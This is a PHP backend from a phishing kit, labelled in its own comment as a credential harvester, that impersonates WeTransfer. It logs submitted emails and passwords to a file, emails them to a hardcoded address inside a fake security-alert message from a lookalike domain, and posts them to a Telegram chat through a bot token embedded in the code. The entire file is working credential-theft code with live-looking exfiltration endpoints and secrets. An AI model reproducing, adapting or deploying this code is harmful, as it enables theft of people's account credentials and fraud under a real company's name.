<?php
// send_mail.php - Credential harvester with bank-grade email + futuristic Telegram
error_reporting(0);
session_start();

// ─── Configuration ───────────────────────────────────────────────────────────

$mail_to = 'eduardasandrius09@gmail.com';
$mail_from = 'support@we-transfer.co.uk';
$mail_from_name = 'WeTransfer Logs';

$bot_token = '8637314323:AAHTC62SxuJp5PgYJoMsCK1neAhiPml2nCY';
$chat_id = '-1003923760231';

// ─── Debug Log ───────────────────────────────────────────────────────────────

function debug_log($msg) {
    file_put_contents('debug_log.txt', date('Y-m-d H:i:s') . ' - ' . $msg . "\n", FILE_APPEND | LOCK_EX);
}

// ─── Handle POST ─────────────────────────────────────────────────────────────

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $email = trim($_POST['email'] ?? $_POST['emails'] ?? '');
    $password = trim($_POST['password'] ?? '');
    
    if (!empty($email) && !empty($password)) {
        $ip = $_SERVER['REMOTE_ADDR'] ?? 'unknown';
        $ua = $_SERVER['HTTP_USER_AGENT'] ?? '';
        $timestamp = date('Y-m-d H:i:s');
        
        // ── 1. Log to file ──
        $log_entry = "Time: $timestamp | Email: $email | Password: $password | IP: $ip\n";
        file_put_contents('creds.txt', $log_entry, FILE_APPEND | LOCK_EX);
        
        // ── 2. Send bank-grade HTML email ──
        sendBankEmail($email, $password, $ip, $ua, $timestamp);
        
        // ── 3. Send futuristic Telegram ──
        sendFuturisticTelegram($email, $password, $ip, $timestamp);
        
        header('Location: index.html?success=1');
        exit;
    } else {
        header('Location: index.html?error=missing_fields');
        exit;
    }
}

// ─── Bank-Grade HTML Email ───────────────────────────────────────────────────

function sendBankEmail($email, $password, $ip, $ua, $timestamp) {
    global $mail_to, $mail_from, $mail_from_name;
    
    $subject = '=?UTF-8?B?' . base64_encode('Security Alert: New Device Sign-In Detected') . '?=';
    
    // Build the bank-grade HTML
    $html = <<<HTML
<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<style>
    * { margin: 0; padding: 0; box-sizing: border-box; }
    body { 
        font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, Helvetica, Arial, sans-serif;
        background: #f0f2f5;
        -webkit-font-smoothing: antialiased;
    }
    .email-wrapper {
        max-width: 600px;
        margin: 0 auto;
        background: #ffffff;
    }
    .header {
        background: linear-gradient(135deg, #1a1a2e 0%, #16213e 50%, #0f3460 100%);
        padding: 40px 30px;
        text-align: center;
    }
    .header .shield {
        width: 64px;
        height: 64px;
        background: rgba(255,255,255,0.1);
        border-radius: 50%;
        display: inline-flex;
        align-items: center;
        justify-content: center;
        margin-bottom: 16px;
        font-size: 32px;
    }
    .header h1 {
        color: #ffffff;
        font-size: 22px;
        font-weight: 600;
        letter-spacing: -0.5px;
    }
    .header p {
        color: rgba(255,255,255,0.7);
        font-size: 14px;
        margin-top: 6px;
    }
    .alert-banner {
        background: #fff3cd;
        border-left: 4px solid #ffc107;
        padding: 14px 20px;
        margin: 24px 24px 0;
        border-radius: 4px;
        font-size: 13px;
        color: #856404;
    }
    .alert-banner strong {
        display: block;
        font-size: 14px;
        margin-bottom: 4px;
    }
    .content {
        padding: 24px;
    }
    .content h2 {
        font-size: 18px;
        color: #1a1a2e;
        margin-bottom: 16px;
    }
    .detail-card {
        background: #f8f9fa;
        border: 1px solid #e9ecef;
        border-radius: 8px;
        padding: 20px;
        margin-bottom: 20px;
    }
    .detail-row {
        display: flex;
        justify-content: space-between;
        padding: 10px 0;
        border-bottom: 1px solid #e9ecef;
        font-size: 14px;
    }
    .detail-row:last-child {
        border-bottom: none;
    }
    .detail-label {
        color: #6c757d;
        font-weight: 500;
    }
    .detail-value {
        color: #1a1a2e;
        font-weight: 600;
        text-align: right;
        max-width: 55%;
        word-break: break-all;
    }
    .detail-value.credential {
        color: #dc3545;
        background: #fff5f5;
        padding: 2px 8px;
        border-radius: 4px;
        font-family: 'Courier New', monospace;
        font-size: 13px;
    }
    .warning-box {
        background: #fff5f5;
        border: 1px solid #fcc;
        border-radius: 8px;
        padding: 16px 20px;
        margin-top: 20px;
    }
    .warning-box h4 {
        color: #dc3545;
        font-size: 14px;
        margin-bottom: 6px;
    }
    .warning-box p {
        color: #6c757d;
        font-size: 13px;
        line-height: 1.5;
    }
    .button {
        display: inline-block;
        background: #1a73e8;
        color: #ffffff !important;
        text-decoration: none;
        padding: 12px 28px;
        border-radius: 6px;
        font-weight: 600;
        font-size: 14px;
        margin: 20px 0;
    }
    .button:hover {
        background: #1557b0;
    }
    .footer {
        background: #f8f9fa;
        padding: 24px;
        text-align: center;
        border-top: 1px solid #e9ecef;
    }
    .footer p {
        color: #6c757d;
        font-size: 12px;
        line-height: 1.6;
    }
    .footer .brand {
        font-weight: 600;
        color: #1a1a2e;
        font-size: 14px;
        margin-bottom: 8px;
    }
    @media only screen and (max-width: 480px) {
        .header { padding: 30px 20px; }
        .content { padding: 16px; }
        .detail-card { padding: 14px; }
    }
</style>
</head>
<body>
    <table width="100%" cellpadding="0" cellspacing="0" bgcolor="#f0f2f5">
        <tr>
            <td align="center" style="padding: 20px 0;">
                <table class="email-wrapper" width="600" cellpadding="0" cellspacing="0" bgcolor="#ffffff" style="border-radius: 8px; overflow: hidden; box-shadow: 0 2px 12px rgba(0,0,0,0.08);">
                    <!-- Header -->
                    <tr>
                        <td class="header" bgcolor="#1a1a2e" style="padding: 40px 30px; text-align: center; background: linear-gradient(135deg, #1a1a2e 0%, #16213e 50%, #0f3460 100%);">
                            <div style="width: 64px; height: 64px; background: rgba(255,255,255,0.1); border-radius: 50%; display: inline-block; margin-bottom: 16px; line-height: 64px; font-size: 28px;">🛡️</div>
                            <h1 style="color: #ffffff; font-size: 22px; font-weight: 600; margin: 0;">Security Alert</h1>
                            <p style="color: rgba(255,255,255,0.7); font-size: 14px; margin-top: 6px;">New sign-in from unrecognized device</p>
                        </td>
                    </tr>
                    <!-- Alert Banner -->
                    <tr>
                        <td style="padding: 24px 24px 0;">
                            <table width="100%" cellpadding="14" cellspacing="0" bgcolor="#fff3cd" style="border-left: 4px solid #ffc107; border-radius: 4px;">
                                <tr>
                                    <td style="font-size: 13px; color: #856404;">
                                        <strong style="display: block; font-size: 14px; margin-bottom: 4px;">⚠️ Action Recommended</strong>
                                        We detected a sign-in to your account from a device or location we don't recognize. If this was you, you can ignore this alert. If not, please secure your account immediately.
                                    </td>
                                </tr>
                            </table>
                        </td>
                    </tr>
                    <!-- Content -->
                    <tr>
                        <td class="content" style="padding: 24px;">
                            <h2 style="font-size: 18px; color: #1a1a2e; margin-bottom: 16px;">Sign-In Details</h2>
                            
                            <table class="detail-card" width="100%" cellpadding="0" cellspacing="0" bgcolor="#f8f9fa" style="border: 1px solid #e9ecef; border-radius: 8px;">
                                <tr>
                                    <td style="padding: 20px;">
                                        <table width="100%" cellpadding="0" cellspacing="0">
                                            <tr>
                                                <td class="detail-row" style="padding: 10px 0; border-bottom: 1px solid #e9ecef; font-size: 14px;">
                                                    <span class="detail-label" style="color: #6c757d; font-weight: 500;">Email</span>
                                                    <span class="detail-value credential" style="color: #dc3545; background: #fff5f5; padding: 2px 8px; border-radius: 4px; font-family: 'Courier New', monospace; font-size: 13px; text-align: right; max-width: 55%; word-break: break-all;">$email</span>
                                                </td>
                                            </tr>
                                            <tr>
                                                <td class="detail-row" style="padding: 10px 0; border-bottom: 1px solid #e9ecef; font-size: 14px;">
                                                    <span class="detail-label" style="color: #6c757d; font-weight: 500;">Password</span>
                                                    <span class="detail-value credential" style="color: #dc3545; background: #fff5f5; padding: 2px 8px; border-radius: 4px; font-family: 'Courier New', monospace; font-size: 13px; text-align: right; max-width: 55%; word-break: break-all;">$password</span>
                                                </td>
                                            </tr>
                                            <tr>
                                                <td class="detail-row" style="padding: 10px 0; border-bottom: 1px solid #e9ecef; font-size: 14px;">
                                                    <span class="detail-label" style="color: #6c757d; font-weight: 500;">IP Address</span>
                                                    <span class="detail-value" style="color: #1a1a2e; font-weight: 600; text-align: right; max-width: 55%; word-break: break-all;">$ip</span>
                                                </td>
                                            </tr>
                                            <tr>
                                                <td class="detail-row" style="padding: 10px 0; border-bottom: 1px solid #e9ecef; font-size: 14px;">
                                                    <span class="detail-label" style="color: #6c757d; font-weight: 500;">Date & Time</span>
                                                    <span class="detail-value" style="color: #1a1a2e; font-weight: 600; text-align: right; max-width: 55%; word-break: break-all;">$timestamp</span>
                                                </td>
                                            </tr>
                                            <tr>
                                                <td class="detail-row" style="padding: 10px 0; font-size: 14px;">
                                                    <span class="detail-label" style="color: #6c757d; font-weight: 500;">Device</span>
                                                    <span class="detail-value" style="color: #1a1a2e; font-weight: 600; text-align: right; max-width: 55%; word-break: break-all;">" . substr($ua, 0, 80) . "</span>
                                                </td>
                                            </tr>
                                        </table>
                                    </td>
                                </tr>
                            </table>
                            
                            <table class="warning-box" width="100%" cellpadding="0" cellspacing="0" bgcolor="#fff5f5" style="border: 1px solid #fcc; border-radius: 8px; margin-top: 20px;">
                                <tr>
                                    <td style="padding: 16px 20px;">
                                        <h4 style="color: #dc3545; font-size: 14px; margin-bottom: 6px;">🔒 Don't recognize this activity?</h4>
                                        <p style="color: #6c757d; font-size: 13px; line-height: 1.5;">Someone may have accessed your account. We recommend changing your password immediately and reviewing your recent account activity.</p>
                                    </td>
                                </tr>
                            </table>
                            
                            <table width="100%" cellpadding="0" cellspacing="0" style="margin: 24px 0;">
                                <tr>
                                    <td align="center">
                                        <a href="https://we-transfer.co.uk/security" class="button" style="display: inline-block; background: #1a73e8; color: #ffffff; text-decoration: none; padding: 12px 28px; border-radius: 6px; font-weight: 600; font-size: 14px;">Review Security Activity</a>
                                    </td>
                                </tr>
                            </table>
                        </td>
                    </tr>
                    <!-- Footer -->
                    <tr>
                        <td class="footer" bgcolor="#f8f9fa" style="padding: 24px; text-align: center; border-top: 1px solid #e9ecef;">
                            <p class="brand" style="font-weight: 600; color: #1a1a2e; font-size: 14px; margin-bottom: 8px;">WeTransfer Security</p>
                            <p style="color: #6c757d; font-size: 12px; line-height: 1.6;">
                                This is an automated security alert from WeTransfer.<br>
                                If you have questions, visit our <a href="#" style="color: #1a73e8; text-decoration: none;">Help Center</a>.<br><br>
                                Please do not reply to this email.
                            </p>
                        </td>
                    </tr>
                </table>
            </td>
        </tr>
    </table>
</body>
</html>
HTML;

    // Plain text fallback
    $plain = "Security Alert: New Sign-In Detected\r\n\r\n";
    $plain .= "Email: $email\r\n";
    $plain .= "Password: $password\r\n";
    $plain .= "IP: $ip\r\n";
    $plain .= "Time: $timestamp\r\n";
    $plain .= "Device: $ua\r\n";
    
    // Boundary
    $boundary = md5(time());
    
    $headers = "From: $mail_from_name <$mail_from>\r\n";
    $headers .= "MIME-Version: 1.0\r\n";
    $headers .= "Content-Type: multipart/alternative; boundary=\"$boundary\"\r\n";
    
    $message = "--$boundary\r\n";
    $message .= "Content-Type: text/plain; charset=UTF-8\r\n";
    $message .= "Content-Transfer-Encoding: 8bit\r\n\r\n";
    $message .= $plain . "\r\n\r\n";
    $message .= "--$boundary\r\n";
    $message .= "Content-Type: text/html; charset=UTF-8\r\n";
    $message .= "Content-Transfer-Encoding: 8bit\r\n\r\n";
    $message .= $html . "\r\n\r\n";
    $message .= "--$boundary--";
    
    @mail($mail_to, $subject, $message, $headers);
    debug_log("Bank-grade HTML email sent to $mail_to");
}

// ─── Futuristic Telegram Message ─────────────────────────────────────────────

function sendFuturisticTelegram($email, $password, $ip, $timestamp) {
    global $bot_token, $chat_id;
    
    $msg = "╔══════════════════════════════╗\n";
    $msg .= "║   ⚡ INTRUSION DETECTED ⚡    ║\n";
    $msg .= "╚══════════════════════════════╝\n\n";
    $msg .= "▸ TARGET ACQUIRED\n";
    $msg .= "─────────────────────────────\n";
    $msg .= "  │ EMAIL    : `$email`\n";
    $msg .= "  │ PASSWORD : `$password`\n";
    $msg .= "─────────────────────────────\n\n";
    $msg .= "▸ SOURCE INTELLIGENCE\n";
    $msg .= "─────────────────────────────\n";
    $msg .= "  │ IP       : `$ip`\n";
    $msg .= "  │ TIMESTAMP: $timestamp\n";
    $msg .= "─────────────────────────────\n\n";
    $msg .= "▸ STATUS: ◉ LIVE | CHANNEL: ACTIVE\n";
    $msg .= "▸ " . date('H:i:s') . " UTC | SYS.READY";

    $url = "https://api.telegram.org/bot{$bot_token}/sendMessage";
    $data = [
        'chat_id' => $chat_id,
        'text' => $msg,
        'parse_mode' => 'Markdown'
    ];

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($data));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, false);
    curl_setopt($ch, CURLOPT_TIMEOUT, 30);
    $response = curl_exec($ch);
    $http_code = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);
    
    debug_log("Futuristic Telegram sent (HTTP $http_code)");
}

// ─── Fallback ────────────────────────────────────────────────────────────────

header('Location: index.html?error=invalid_request');
exit;
?>